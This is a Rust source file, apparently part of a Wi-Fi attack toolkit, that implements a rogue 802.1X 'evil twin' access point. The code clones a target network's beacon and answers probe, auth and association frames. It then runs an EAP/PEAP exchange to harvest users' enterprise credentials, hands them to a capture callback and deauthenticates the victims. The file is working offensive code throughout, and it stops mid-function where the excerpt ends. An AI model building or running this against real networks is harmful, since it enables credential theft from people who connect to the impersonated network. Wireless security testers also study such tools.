//! EnterpriseAP: the rogue 802.1X twin's beacon + EAP responder + per-client state
//! (mechanism only; port of `campaigns/enterprise/responder.py`).
//!
//! FakeAp-shaped (EAPHammer-PARITY 3.2 item 7, ADR 3): it clones the target's beacon,
//! answers probe/auth/assoc, and — instead of the WPA2 4-way — drives an [`EapEngine`]
//! over EAPOL Type-0 frames for every station that associates with an enterprise AKM.
//!
//! Three integration traps this module is built around:
//!
//! - **(a)** EAP data frames must be handled *before* the stray-data branch, or a
//!   supplicant mid-exchange gets deauthed as "a data frame from a STA not associated".
//! - **(b)** M1 is *suppressed* until EAP completes: an 802.1X client waits for
//!   EAP-Success before any EAPOL-Key traffic, so the responder never sends M1 on the
//!   enterprise path.
//! - **(c)** The WPA2 M1/`record_m1` path stays intact for dual-mode (PSK) associations,
//!   so the twin still behaves like a normal WPA2-PSK AP when a PSK client shows up.
//!
//! The engine is synchronous; the baseline's asyncio tasks (beacon loop, per-client
//! watchdog, request retransmission, M1 resend loop) become deadline state on each client
//! record that [`EnterpriseResponder::tick`] advances — ADR-0002 (std threads, no async
//! runtime). The campaign owns the poll cadence and injects the returned frames.
//!
//! Typed differences vs the baseline:
//!
//! - `on_rx`/`tick` return the frames to inject instead of calling
//!   `asyncio.create_task(self._send_in_order(...))`; the campaign injects them in order.
//!   A TX failure therefore surfaces to the campaign (which logs and keeps beaconing),
//!   not to an internal retry — the baseline's beacon task logs once per failure run.
//! - Watchdog/retransmit/M1 cadence is bounded by the campaign's poll interval (the
//!   baseline's tasks sleep their own durations); with a 100 ms poll every deadline below
//!   fires at the first poll at or after it, so windows are ±one poll.
//! - `rec.handler` (the injected `PeapHandler`) is not reachable from outside the engine;
//!   phase tracking reads it back through `EapEngine::handler_established(EAP_TYPE_PEAP)`
//!   (the `MethodHandler::established` seam) plus a `peap` flag on the record, matching
//!   the baseline's `rec.handler is None` early-return for cleartext strategies.
//! - The M1 ANonce comes from `/dev/urandom` (`wifit3_crypto::dh::os_random`) like the
//!   baseline's `os.urandom(32)`.

use std::collections::HashMap;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use wifit3_protocol::ap::{assoc_resp_with_beacon, auth_resp, eapol_m1};
use wifit3_protocol::deauth::build_deauth;
use wifit3_protocol::eapol::LLC_SNAP_EAPOL;
use wifit3_protocol::ie::iter_information_elements;
use wifit3_protocol::mac::mac_to_str;
use wifit3_protocol::packet::{Packet, PacketBody};
use wifit3_types::dot11::{is_psk_akm, is_sae_akm};
use wifit3_types::newtypes::Channel;

use crate::eap::engine::{EapEngine, EngineState};
use crate::eap::inner::Capture;
use crate::eap::packet::EAP_TYPE_PEAP;

/// 100 TU between beacons (the baseline's `_BEACON_PERIOD_S`).
pub const BEACON_PERIOD: Duration = Duration::from_micros(102_400);
/// 24B MAC header + timestamp, interval, capability.
const BEACON_BODY: usize = 36;
/// Beacon-only element: a probe response omits it.
const ELEMID_TIM: u8 = 5;
const STATUS_INVALID_PMKID: u16 = 53;
const STATUS_NOT_SUPPORTED_AUTH_ALG: u16 = 13;
const AUTH_ALG_SAE: u16 = 3;
/// hostapd wpa_auth.c `eapapol_key_timeout_first`.
const EAPOL_KEY_TIMEOUT_FIRST: Duration = Duration::from_millis(100);
/// hostapd wpa_auth.c `eapapol_key_timeout_subseq`.
const EAPOL_KEY_TIMEOUT_SUBSEQ: Duration = Duration::from_secs(1);
/// hostapd ap_config.c: M1 sends per 4-way.
const WPA_PAIRWISE_UPDATE_COUNT: u32 = 4;

// EAPOL protocol numbers (IEEE 802.1X): Start and Logoff carry no EAP body.
const EAPOL_START: u8 = 1;
const EAPOL_LOGOFF: u8 = 2;
const EAPOL_KEY: u8 = 3;

// Deauth reasons: unspecified for a failed/idle exchange, "sending STA is leaving" once
// we are done with a captured or logged-off station, stray-data from a nonassociated STA.
const DEAUTH_REASON_UNSPECIFIED: u16 = 1;
const DEAUTH_REASON_LEAVING: u16 = 3;
const DEAUTH_REASON_STRAY: u16 = 7;

/// hostapd `eap_retransmit`: bounded retries per request, polled at the watchdog rate.
const RETRANSMIT_PERIOD: Duration = Duration::from_secs(1);
const RETRANSMIT_MAX: u32 = 3;

/// A station that associates but never answers an EAP-Request is deauthed after this; a
/// captured station gets this much grace to take the EAP-Success before we deauth it (the
/// N4 silent-peer case never answers, so the grace is what ends the exchange).
pub const DEFAULT_IDLE_TIMEOUT: Duration = Duration::from_secs(15);
pub const DEFAULT_POST_CAPTURE_GRACE: Duration = Duration::from_secs(2);

/// One station's position in the enterprise exchange (the baseline's `EnterpriseClientPhase`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum EnterpriseClientPhase {
    Authed = 1,
    Assoced = 2,
    /// EAP-Request/Identity sent, awaiting the response.
    EapStart = 3,
    /// PEAP offered, TLS tunnel not established yet.
    EapTls = 4,
    /// Tunnel up, inner method negotiating.
    EapInner = 5,
    /// Credential captured, EAP-Success sent.
    Captured = 6,
    /// Exchange failed closed, station deauthed.
    Failed = 7,
}

/// The phases a watchdog watches (the baseline's `_ACTIVE_PHASES`).
fn is_active_phase(phase: EnterpriseClientPhase) -> bool {
    matches!(
        phase,
        EnterpriseClientPhase::EapStart
            | EnterpriseClientPhase::EapTls
            | EnterpriseClientPhase::EapInner
    )
}

/// Per-station state: the engine, its captures, and every deadline the tick advances.
pub struct EnterpriseClientProgress {
    pub phase: EnterpriseClientPhase,
    engine: Option<EapEngine>,
    /// True when this exchange runs the PEAP outer method (the baseline's `rec.handler`).
    peap: bool,
    captures: Vec<Capture>,
    /// Clock reading of the last frame this client answered.
    last_activity: Duration,
    /// Every EAP frame seen from this client, answered or not.
    frames_received: usize,
    captured_at: Option<Duration>,
    /// `on_capture` already fired for this exchange.
    reported: bool,
    pub deauthed: bool,
    /// WPA2 dual-mode path only.
    anonce: Vec<u8>,
    replay: u64,
    // hostapd eap_retransmit state: the outstanding request, the frames_received it was
    // armed against, the send clock, and the retries left.
    retransmit_frame: Option<Vec<u8>>,
    retransmit_seen: usize,
    retransmit_sent_at: Option<Duration>,
    retransmit_left: u32,
    // WPA2 M1 resend state (trap (c)).
    m1_pending: bool,
    m1_count: u32,
    m1_next_at: Option<Duration>,
}

/// Manual Debug: the engine is not Debug (its handler registry holds `dyn` handlers);
/// its state stands in.
impl std::fmt::Debug for EnterpriseClientProgress {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("EnterpriseClientProgress")
            .field("phase", &self.phase)
            .field("engine", &self.engine.as_ref().map(|e| e.state()))
            .field("peap", &self.peap)
            .field("captures", &self.captures.len())
            .field("frames_received", &self.frames_received)
            .field("reported", &self.reported)
            .field("deauthed", &self.deauthed)
            .finish()
    }
}

impl EnterpriseClientProgress {
    fn new(phase: EnterpriseClientPhase, peap: bool) -> Self {
        Self {
            phase,
            engine: None,
            peap,
            captures: Vec::new(),
            last_activity: Duration::ZERO,
            frames_received: 0,
            captured_at: None,
            reported: false,
            deauthed: false,
            anonce: Vec::new(),
            replay: 1,
            retransmit_frame: None,
            retransmit_seen: 0,
            retransmit_sent_at: None,
            retransmit_left: 0,
            m1_pending: false,
            m1_count: 0,
            m1_next_at: None,
        }
    }

    fn has_method_creds(&self) -> bool {
        self.captures.iter().any(|c| c.method != "identity")
    }
}

/// The responder's counters (the baseline's `EnterpriseApStats`).
#[derive(Debug, Default)]
pub struct EnterpriseApStats {
    pub probes_direct: usize,
    pub probes_wildcard: usize,
    pub auth: usize,
    pub assoc: usize,
    pub eap_started: usize,
    pub captured: usize,
    pub failed: usize,
    pub m2: usize,
    pub clients: HashMap<String, EnterpriseClientProgress>,
}

/// Fires with `(client_mac, captures)` exactly once per exchange, at whichever exit
/// carries method credentials (the baseline's `on_capture`).
pub type CaptureCallback = Box<dyn FnMut(String, Vec<Capture>) + Send>;

/// Configuration the campaign hands the responder (the baseline's keyword surface).
pub struct EnterpriseOptions {
    /// Outer negotiation strategy: `"peap"` (default) or `"cleartext"`.
    pub strategy: String,
    /// Inner-method strategy for the PEAP tunnel.
    pub inner_strategy: String,
    /// Fires with `(client_mac, captures)` exactly once per exchange (the baseline's
    /// `on_capture`).
    pub on_capture: Option<CaptureCallback>,
    /// Records our own injected M1 frames into the sink (the baseline's `record_m1`).
    pub record_m1: Option<Box<dyn FnMut(Vec<u8>) + Send>>,
    pub idle_timeout: Duration,
    pub post_capture_grace: Duration,
    /// Monotonic-ish clock in seconds; tests inject a counter (the baseline's `clock`).
    pub clock: Option<Box<dyn Fn() -> Duration + Send>>,
}

impl Default for EnterpriseOptions {
    fn default() -> Self {
        Self {
            strategy: "peap".to_string(),
            inner_strategy: "balanced".to_string(),
            on_capture: None,
            record_m1: None,
            idle_timeout: DEFAULT_IDLE_TIMEOUT,
            post_capture_grace: DEFAULT_POST_CAPTURE_GRACE,
            clock: None,
        }
    }
}

/// One rogue 802.1X BSS: the twin beacon's frames, the mgmt responder, and a per-station
/// EAP server. Synchronous: [`EnterpriseResponder::on_rx`] consumes one parsed frame and
/// [`EnterpriseResponder::tick`] advances every deadline; both return the frames to inject.
pub struct EnterpriseResponder {
    bssid: [u8; 6],
    ssid_bytes: Vec<u8>,
    channel: Channel,
    twin_beacon: Vec<u8>,
    probe_resp: Vec<u8>,
    strategy: String,
    stats: EnterpriseApStats,
    on_capture: Option<CaptureCallback>,
    record_m1: Option<Box<dyn FnMut(Vec<u8>) + Send>>,
    idle_timeout: Duration,
    post_capture_grace: Duration,
    clock: Box<dyn Fn() -> Duration + Send>,
    beacon_next_at: Option<Duration>,
}

impl EnterpriseResponder {
    /// Build the responder. The outer/inner strategies are validated here (the baseline
    /// raises from `EapEngine`/`get_inner_strategy` at exchange start; failing at setup
    /// keeps a misconfigured campaign from ever touching the radio).
    pub fn new(
        bssid: [u8; 6],
        ssid_bytes: Vec<u8>,
        channel: Channel,
        twin_beacon: Vec<u8>,
        mut options: EnterpriseOptions,
    ) -> Result<Self, String> {
        if crate::eap::strategy::negotiation_strategy(&options.strategy).is_none() {
            return Err(format!("unknown strategy {:?}", options.strategy));
        }
        if options.strategy == "peap" {
            crate::eap::strategy::get_inner_strategy(&options.inner_strategy)?;
        }
        let probe_resp = probe_resp_from(&twin_beacon);
        let clock = options.clock.take().unwrap_or_else(|| {
            let start = SystemTime::now();
            Box::new(move || start.duration_since(UNIX_EPOCH).unwrap_or_default())
        });
        Ok(Self {
            bssid,
            ssid_bytes,
            channel,
            twin_beacon,
            probe_resp,
            strategy: options.strategy,
            stats: EnterpriseApStats::default(),
            on_capture: options.on_capture,
            record_m1: options.record_m1,
            idle_timeout: options.idle_timeout,
            post_capture_grace: options.post_capture_grace,
            clock,
            beacon_next_at: None,
        })
    }

    pub fn stats(&self) -> &EnterpriseApStats {
        &self.stats
    }

    /// Every station that ran (or is running) an EAP exchange — the WPA2 dual-mode clients
    /// are not part of the enterprise campaign's completion story.
    pub fn eap_clients(&self) -> Vec<&EnterpriseClientProgress> {
        self.stats
            .clients
            .values()
            .filter(|rec| rec.engine.is_some() || rec.phase >= EnterpriseClientPhase::EapStart)
            .collect()
    }

    /// True when every EAP station has been deauthed out of its exchange (the campaign's
    /// auto-stop condition, once at least one capture landed).
    pub fn all_eap_done(&self) -> bool {
        let clients = self.eap_clients();
        !clients.is_empty()
            && clients.iter().all(|rec| rec.deauthed || rec.phase == EnterpriseClientPhase::Failed)
    }

    /// Feed one parsed RX frame; returns the frames to inject, in order.
    pub fn on_rx(&mut self, pkt: &Packet) -> Vec<Vec<u8>> {
        let now = (self.clock)();
        let raw = pkt.base.raw.clone();
        if raw.len() < 24 {
            return Vec::new();
        }
        let client = raw[10..16].to_vec();
        let to_ds = pkt.base.to_ds;
        if matches!(pkt.body, PacketBody::Eap { .. }) {
            // Trap (a): the EAP branch comes BEFORE the stray-data branch, or a
            // supplicant mid-exchange is deauthed as "data from a STA not associated".
            if to_ds && raw[4..10] == self.bssid {
                return self.on_eap(&raw, &client, now);
            }
            return Vec::new();
        }
        if matches!(pkt.body, PacketBody::Eapol(_)) {
            if raw[4..10] == self.bssid {
                // EAPOL to us, not the real AP on this channel.
                return self.on_eapol(pkt, &client, now);
            }
            return Vec::new();
        }
        if pkt.base.type_id == 2 {
            // A data frame to us from a STA not associated.
            if to_ds && raw[4..10] == self.bssid && !self.associated(&client) {
                return vec![self.deauth_frame(&client, DEAUTH_REASON_STRAY)];
            }
            return Vec::new();
        }
        if pkt.base.type_id != 0 {
            return Vec::new();
        }
        let subtype = pkt.base.subtype_id;
        if subtype == 0x04 {
            // Probe request: answered regardless of the addressing.
            return self.on_probe(pkt, &client);
        }
        if raw[4..10] != self.bssid {
            // Auth/assoc must be addressed to us.
            return Vec::new();
        }
        if subtype == 0x0B {
            return self.on_auth(&raw, &client);
        }
        if subtype == 0x00 || subtype == 0x02 {
            return self.on_assoc(pkt, &client, now);
        }
        Vec::new()
    }

    /// Advance every deadline (beacon, per-client retransmission/watchdog, M1 resends);
    /// returns the frames to inject, in order. The campaign calls this once per poll.
    pub fn tick(&mut self) -> Vec<Vec<u8>> {
        let now = (self.clock)();
        let mut frames = Vec::new();
        // Beacon loop: 100 TU period, deadline-driven within the campaign's poll cadence.
        if self.beacon_next_at.is_none_or(|due| now >= due) {
            frames.push(self.restamp(&self.twin_beacon));
            self.beacon_next_at = Some(now + BEACON_PERIOD);
        }
        let keys: Vec<String> = self.stats.clients.keys().cloned().collect();
        for cs in keys {
            self.tick_client(&cs, now, &mut frames);
        }
        frames
    }

    fn tick_client(&mut self, cs: &str, now: Duration, frames: &mut Vec<Vec<u8>>) {
        // 1. Watchdog: end every exchange that stops making progress.
        let action = {
            let Some(rec) = self.stats.clients.get(cs) else {
                return;
            };
            watchdog_action(rec, self.idle_timeout, self.post_capture_grace, now)
        };
        if let Some(action) = action {
            if action.report {
                self.report_exchange(cs);
            }
            let mac = match wifit3_protocol::mac::str_to_mac(cs) {
                Ok(mac) => mac,
                Err(_) => return,
            };
            let Some(rec) = self.stats.clients.get_mut(cs) else {
                return;
            };
            rec.deauthed = true;
            if !action.grace_only {
                rec.phase = EnterpriseClientPhase::Failed;
                self.stats.failed += 1;
            }
            frames.push(self.deauth_frame(&mac, action.reason));
            return;
        }
        // 2. Request retransmission (hostapd eap_retransmit, bounded).
        self.tick_retransmit(cs, now, frames);
        // 3. WPA2 dual-mode M1 resends (trap (c)).
        self.tick_m1(cs, now, frames);
    }

    fn tick_retransmit(&mut self, cs: &str, now: Duration, frames: &mut Vec<Vec<u8>>) {
        let Some(rec) = self.stats.clients.get_mut(cs) else {
            return;
        };
        let Some(frame) = rec.retransmit_frame.clone() else {
            return;
        };
        if rec.phase == EnterpriseClientPhase::Captured
            || rec.phase == EnterpriseClientPhase::Failed
        {
            rec.retransmit_frame = None;
            return;
        }
        if rec.frames_received != rec.retransmit_seen {
            // The station answered: stop retransmitting.
            rec.retransmit_frame = None;
            return;
        }
        // The baseline counts polls (`poll % _RETRANSMIT_POLLS == 0`) because its tasks
        // sleep a fixed interval; gating on elapsed time is equivalent under a fixed
        // campaign poll cadence and survives a varying one.
        let due = rec
            .retransmit_sent_at
            .is_some_and(|sent_at| now.saturating_sub(sent_at) >= RETRANSMIT_PERIOD);
        if !due {
            return;
        }
        rec.retransmit_sent_at = Some(now);
        rec.retransmit_left = rec.retransmit_left.saturating_sub(1);
        if rec.retransmit_left == 0 {
            rec.retransmit_frame = None;
        }
        frames.push(frame);
    }

    fn tick_m1(&mut self, cs: &str, now: Duration, frames: &mut Vec<Vec<u8>>) {
        let Some(rec) = self.stats.clients.get_mut(cs) else {
            return;
        };
        if !rec.m1_pending {
            return;
        }
        let due = rec.m1_next_at.is_some_and(|due| now >= due);
        if !due {
            return;
        }
        rec.replay += 1;
        rec.m1_count += 1;
        let mac = match wifit3_protocol::mac::str_to_mac(cs) {
            Ok(mac) => mac,
            Err(_) => {
                rec.m1_pending = false;
                return;
            }
        };
        match eapol_m1(&self.bssid, &mac, &rec.anonce, rec.replay) {
            Ok(m1) => {
                if let Some(record) = self.record_m1.as_mut() {
                    record(m1.clone());
                }
                frames.push(m1);
            }
            Err(_) => {
                rec.m1_pending = false;
                return;
            }
        }
        if rec.m1_count >= WPA_PAIRWISE_UPDATE_COUNT {
            rec.m1_pending = false;
            rec.m1_next_at = None;
        } else {
            rec.m1_next_at = Some(now + EAPOL_KEY_TIMEOUT_SUBSEQ);
        }
    }

    fn associated(&self, client: &[u8]) -> bool {
        self.stats
            .clients
            .get(&mac_to_str(client))
            .is_some_and(|rec| rec.phase >= EnterpriseClientPhase::Assoced)
    }

    fn on_probe(&mut self, pkt: &Packet, client: &[u8]) -> Vec<Vec<u8>> {
        // The SSID element as sent: wildcard (empty/absent), direct (ours), or ignored.
        match pkt.base.ssid_bytes.as_deref() {
            Some(sent) if sent == self.ssid_bytes.as_slice() => self.stats.probes_direct += 1,
            Some(_) => return Vec::new(),
            None => self.stats.probes_wildcard += 1,
        }
        if self.probe_resp.is_empty() {
            return Vec::new();
        }
        // Addr1 is zeroed in the template; the client is spliced in per probe.
        let mut frame = self.probe_resp[..4].to_vec();
        frame.extend_from_slice(client);
        frame.extend_from_slice(&self.probe_resp[10..]);
        vec![self.restamp(&frame)]
    }

    fn on_auth(&mut self, raw: &[u8], client: &[u8]) -> Vec<Vec<u8>> {
        self.stats.auth += 1;
        let cs = mac_to_str(client);
        self.cancel_m1(&cs);
        if raw.len() >= 26 && u16::from_le_bytes([raw[24], raw[25]]) == AUTH_ALG_SAE {
            // Refuse SAE as an AP without it does (hostapd: sequence 2, status 13).
            return vec![auth_resp(
                &self.bssid,
                client,
                AUTH_ALG_SAE,
                STATUS_NOT_SUPPORTED_AUTH_ALG,
            )];
        }
        self.advance(&cs, EnterpriseClientPhase::Authed, false);
        vec![auth_resp(&self.bssid, client, 0, 0)]
    }

    fn on_assoc(&mut self, pkt: &Packet, client: &[u8], now: Duration) -> Vec<Vec<u8>> {
        self.stats.assoc += 1;
        let cs = mac_to_str(client);
        self.cancel_m1(&cs);
        self.reset_eap(&cs);
        let reassoc = pkt.base.subtype_id == 0x02;
        let akm = match &pkt.body {
            PacketBody::AssocRequest { assoc_akm } => *assoc_akm,
            _ => None,
        };
        if let Some(akm) = akm {
            if is_sae_akm(akm) {
                // SAE after our open auth means a cached SAE key we don't hold: refuse
                // it, as hostapd does.
                return vec![self.assoc_response(client, reassoc, STATUS_INVALID_PMKID)];
            }
            if is_psk_akm(akm) {
                // Trap (c): the WPA2 path stays whole for dual-mode PSK stations.
                self.advance(&cs, EnterpriseClientPhase::Assoced, false);
                let anonce = match wifit3_crypto::dh::os_random(32) {
                    Ok(anonce) => anonce,
                    Err(_) => return Vec::new(),
                };
                let Some(rec) = self.stats.clients.get_mut(&cs) else {
                    return Vec::new();
                };
                rec.anonce = anonce.clone();
                rec.replay = 1;
                rec.m1_pending = true;
                rec.m1_count = 1;
                rec.m1_next_at = Some(now + EAPOL_KEY_TIMEOUT_FIRST);
                let m1 = match eapol_m1(&self.bssid, client, &anonce, 1) {
                    Ok(m1) => m1,
                    Err(_) => return Vec::new(),
                };
                if let Some(record) = self.record_m1.as_mut() {
                    record(m1.clone());
                }
                let response = self.assoc_response(client, reassoc, 0);
                return vec![response, m1];
            }
        }
        // Enterprise (or an AKM we cannot read): the 802.1X path. Trap (b): no M1 — the
        // client waits for EAP-Success, so the first 802.1X frame after the assoc response
        // is the EAP-Request/Identity the engine just built.
        self.advance(&cs, EnterpriseClientPhase::Assoced, false);
        let response = self.assoc_response(client, reassoc, 0);
        let eap_frame = self.begin_eap(&cs, client, now);
        vec![response, eap_frame]
    }

    fn assoc_response(&self, client: &[u8], reassoc: bool, status: u16) -> Vec<u8> {
        assoc_resp_with_beacon(
            &self.bssid,
            client,
            1,
            i32::from(u8::from(self.channel)),
            status,
            reassoc,
            &self.twin_beacon,
        )
    }

    fn on_eapol(&mut self, pkt: &Packet, client: &[u8], now: Duration) -> Vec<Vec<u8>> {
        let etype = eapol_type(&pkt.base.raw);
        let cs = mac_to_str(client);
        match etype {
            Some(EAPOL_START) => {
                // A client may kick off EAP itself after associating (hostapd answers
                // EAPOL-Start with EAP-Request/Identity). Mid-exchange Starts are ignored.
                let start = self.stats.clients.get(&cs).is_some_and(|rec| {
                    rec.phase == EnterpriseClientPhase::Assoced && rec.engine.is_none()
                });
                if start {
                    return vec![self.begin_eap(&cs, client, now)];
                }
            }
            Some(EAPOL_LOGOFF) => {
                // The station tore the exchange down itself. Anything already captured is
                // still the deliverable: report it before the engine goes away.
                let teardown = self.stats.clients.get(&cs).is_some_and(|rec| {
                    rec.engine.is_some()
                        && rec.phase != EnterpriseClientPhase::Captured
                        && rec.phase != EnterpriseClientPhase::Failed
                });
                if teardown {
                    self.report_exchange(&cs);
                    if let Some(rec) = self.stats.clients.get_mut(&cs) {
                        rec.engine = None;
                        rec.phase = EnterpriseClientPhase::Failed;
                        rec.deauthed = true;
                    }
                    self.stats.failed += 1;
                    return vec![self.deauth_frame(client, DEAUTH_REASON_LEAVING)];
                }
            }
            Some(EAPOL_KEY) => {
                // An M2 only means something on the WPA2 dual-mode path; an EAP-mode
                // station has no EAPOL-Key traffic until EAP-Success.
                if let PacketBody::Eapol(data) = &pkt.body {
                    if data.msg_num == 2 {
                        self.cancel_m1(&cs);
                        let counts =
                            self.stats.clients.get(&cs).is_none_or(|rec| rec.engine.is_none());
                        if counts {
                            self.stats.m2 += 1;
                        }
                    }
                }
            }
            _ => {}
        }
        Vec::new()
    }

    /// Create the station's engine, arm the watchdog and retransmission, and return the
    /// first frame to inject (EAP-Request/Identity).
    fn begin_eap(&mut self, cs: &str, client: &[u8], now: Duration) -> Vec<u8> {
        let peap = self.strategy == "peap";
        let engine = EapEngine::new(&self.bssid, client, &self.strategy, None)
            .expect("the responder's strategy/keys are valid");
        let rec =
            self.stats.clients.entry(cs.to_string()).or_insert_with(|| {
                EnterpriseClientProgress::new(EnterpriseClientPhase::Assoced, peap)
            });
        rec.engine = Some(engine);
        rec.peap = peap;
        rec.captures = Vec::new();
        rec.reported = false;
        rec.phase = EnterpriseClientPhase::EapStart;
        rec.last_activity = now;
        self.stats.eap_started += 1;
        let frame = rec.engine.as_mut().expect("engine just installed").start();
        rec.retransmit_frame = Some(frame.clone());
        rec.retransmit_seen = rec.frames_received;
        rec.retransmit_sent_at = Some(now);
        rec.retransmit_left = RETRANSMIT_MAX;
        frame
    }

    /// Drop any engine/state for a station that (re)associates: a fresh exchange starts
    /// clean. Pending captures are discarded, not reported — a station that reassociates
    /// mid-exchange never completed it, and (re)association is the station's own restart.
    fn reset_eap(&mut self, cs: &str) {
        let Some(rec) = self.stats.clients.get_mut(cs) else {
            return;
        };
        rec.retransmit_frame = None;
        rec.engine = None;
        rec.captures = Vec::new();
        rec.reported = false;
        rec.deauthed = false;
    }

    fn on_eap(&mut self, raw: &[u8], client: &[u8], now: Duration) -> Vec<Vec<u8>> {
        let cs = mac_to_str(client);
        let known = self.stats.clients.get(&cs).is_some_and(|rec| {
            rec.engine.is_some()
                && rec.phase != EnterpriseClientPhase::Captured
                && rec.phase != EnterpriseClientPhase::Failed
        });
        if !known {
            // EAP from a station with no exchange, or late retransmits after it is over.
            return Vec::new();
        }
        let result = {
            let rec = self.stats.clients.get_mut(&cs).expect("checked above");
            rec.retransmit_frame = None;
            rec.last_activity = now;
            rec.frames_received += 1;
            rec.engine.as_mut().expect("checked above").process(raw)
        };
        let mut frames = Vec::new();
        if !result.tx_frames.is_empty() {
            if !result.done {
                let rec = self.stats.clients.get_mut(&cs).expect("alive");
                rec.retransmit_frame = result.tx_frames.last().cloned();
                rec.retransmit_seen = rec.frames_received;
                rec.retransmit_sent_at = Some(now);
                rec.retransmit_left = RETRANSMIT_MAX;
            }
            frames.extend(result.tx_frames);
        }
        if !result.captures.is_empty() {
            // Captures land per round — bookkeeping happens here, but the phase and the
            // report to the campaign happen once, at exchange end.
            self.stats.clients.get_mut(&cs).expect("alive").captures.extend(result.captures);
        }
        if result.done && result.state == EngineState::Success {
            let rec = self.stats.clients.get_mut(&cs).expect("alive");
            rec.phase = EnterpriseClientPhase::Captured;
            rec.captured_at = Some(now);
            self.report_exchange(&cs);
        } else if result.done && result.state == EngineState::Failure {
            // ADR 6: no EAP-Failure goes out; the campaign deauths the station instead.
            // A malformed or hostile peer can still fail an exchange that already
            // captured — the credential is the deliverable, so report it first.
            self.report_exchange(&cs);
            let rec = self.stats.clients.get_mut(&cs).expect("alive");
            rec.phase = EnterpriseClientPhase::Failed;
            rec.deauthed = true;
            self.stats.failed += 1;
            frames.push(self.deauth_frame(client, DEAUTH_REASON_UNSPECIFIED));
        } else if result.done {
            // SUCCESS without captures is unreachable through the engine; fail closed.
            let rec = self.stats.clients.get_mut(&cs).expect("alive");
            rec.phase = EnterpriseClientPhase::Failed;
            rec.deauthed = true;
            self.stats.failed += 1;
            frames.push(self.deauth_frame(client, DEAUTH_REASON_UNSPECIFIED));
        } else {
            self.update_phase(&cs);
        }
        frames
    }

    /// Hand an exchange's cumulative captures to the campaign exactly once. Every exit
    /// that can carry method credentials funnels through here; a bare Identity is not the
    /// deliverable, so Identity-only exchanges are never reported. The report is one-shot
    /// (`reported` is set before the call), so a throwing consumer loses this exchange's
    /// file but never invites a second attempt.
    fn report_exchange(&mut self, cs: &str) {
        let pending = {
            let Some(rec) = self.stats.clients.get_mut(cs) else {
                return;
            };
            if rec.reported || !rec.has_method_creds() {
                return;
            }
            rec.reported = true;
            rec.captures.clone()
        };
        self.stats.captured += 1;
        if let Some(callback) = self.on_capture.as_mut() {
            callback(cs.to_string(), pending);
        }
    }

    /// Track the tunnel phases off the engine (the baseline's `_update_phase`):
    /// NEGOTIATING before the tunnel is up is the TLS phase; established means the inner
    /// method is running. Cleartext exchanges have no handler and stay put.
    fn update_phase(&mut self, cs: &str) {
        let Some(rec) = self.stats.clients.get_mut(cs) else {
            return;
        };
        if rec.phase == EnterpriseClientPhase::Captured
            || rec.phase == EnterpriseClientPhase::Failed
        {
            return;
        }
        if !rec.peap {
            return;
        }
        let Some(engine) = &rec.engine else {
            return;
        };
        if engine.handler_established(EAP_TYPE_PEAP).unwrap_or(false) {
            if rec.phase < EnterpriseClientPhase::EapInner {
                rec.phase = EnterpriseClientPhase::EapInner;
            }
        } else if engine.state() == EngineState::Negotiating
            && rec.phase < EnterpriseClientPhase::EapTls
        {
            rec.phase = EnterpriseClientPhase::EapTls;
        }
    }

    fn cancel_m1(&mut self, cs: &str) {
        if let Some(rec) = self.stats.clients.get_mut(cs) {
            rec.m1_pending = false;
            rec.m1_next_at = None;
        }
    }

    fn advance(&mut self, cs: &str, phase: EnterpriseClientPhase, peap: bool) {
        let rec = self
            .stats
            .clients
            .entry(cs.to_string())
            .or_insert_with(|| EnterpriseClientProgress::new(phase, peap));
        if phase > rec.phase {
            rec.phase = phase;
        }
    }

    fn deauth_frame(&self, client: &[u8], reason: u16) -> Vec<u8> {
        build_deauth(client, &self.bssid, &self.bssid, reason, false, [0, 0])
    }

    /// The twin beacon with a fresh timestamp (the baseline's `_restamp`).
    fn restamp(&self, frame: &[u8]) -> Vec<u8> {
        let now_us =
            SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_micros() as u64).unwrap_or(0);
        let mut out = frame[..frame.len().min(24)].to_vec();
        out.resize(24, 0);
        out.extend_from_slice(&now_us.to_le_bytes());
        if frame.len() > 32 {
            out.extend_from_slice(&frame[32..]);
        }
        out
    }
}

/// The watchdog's verdict for one client at `now` (the baseline's `_client_watchdog`).
struct WatchdogAction {
    reason: u16,
    /// The credential is in hand: report it before the exchange is written off.
    report: bool,
    /// The CAPTURED grace expiry: deauth without the failed bookkeeping.
    grace_only: bool,
}

fn watchdog_action(
    rec: &EnterpriseClientProgress,
    idle_timeout: Duration,
    post_capture_grace: Duration,
    now: Duration,
) -> Option<WatchdogAction> {
    if rec.phase == EnterpriseClientPhase::Captured {
        let at = rec.captured_at?;
        if now.saturating_sub(at) >= post_capture_grace {
            return Some(WatchdogAction {
                reason: DEAUTH_REASON_LEAVING,
                report: false,
                grace_only: true,
            });
        }
        return None;
    }
    if !is_active_phase(rec.phase) {
        // AUTHED/ASSOCED/FAILED: nothing the watchdog ends here.
        return None;
    }
    // Once a method credential is in hand the exchange is a formality: a peer that goes
    // silent here (the N4 case) gets the short grace window, not the full idle timeout.
    let has_creds = rec.has_method_creds();
    let timeout = if has_creds { post_capture_grace } else { idle_timeout };
    if now.saturating_sub(rec.last_activity) >= timeout {
        Some(WatchdogAction {
            reason: if has_creds { DEAUTH_REASON_LEAVING } else { DEAUTH_REASON_UNSPECIFIED },
            report: has_creds,
            grace_only: false,
        })
    } else {
        None
    }
}

/// The EAPOL protocol number of a data frame, or `None` without the LLC/SNAP signature
/// (the baseline's `_eapol_type`: search bytes 24..40, the type sits after the 8-byte
/// signature plus the EAPOL version octet).
fn eapol_type(raw: &[u8]) -> Option<u8> {
    let window = raw.get(24..40.min(raw.len()))?;
    let index = window.windows(LLC_SNAP_EAPOL.len()).position(|w| w == LLC_SNAP_EAPOL)?;
    let type_at = 24 + index + LLC_SNAP_EAPOL.len() + 1;
    raw.get(type_at).copied()
}

/// The twin beacon as a probe response, so both advertise the same network: same fixed
/// fields and elements minus the TIM. Addr1 is zeroed; the client is spliced in per probe
/// (the baseline's `_probe_resp_from`).
fn probe_resp_from(beacon: &[u8]) -> Vec<u8> {
    if beacon.len() < BEACON_BODY {
        return Vec::new();
    }
    let mut elements = Vec::new();
    for (tag, _body, elem) in iter_information_elements(beacon, BEACON_BODY) {
        if tag != ELEMID_TIM {
            elements.extend_from_slice(elem);
        }
    }
    let mut out = vec![0x50, 0x00];
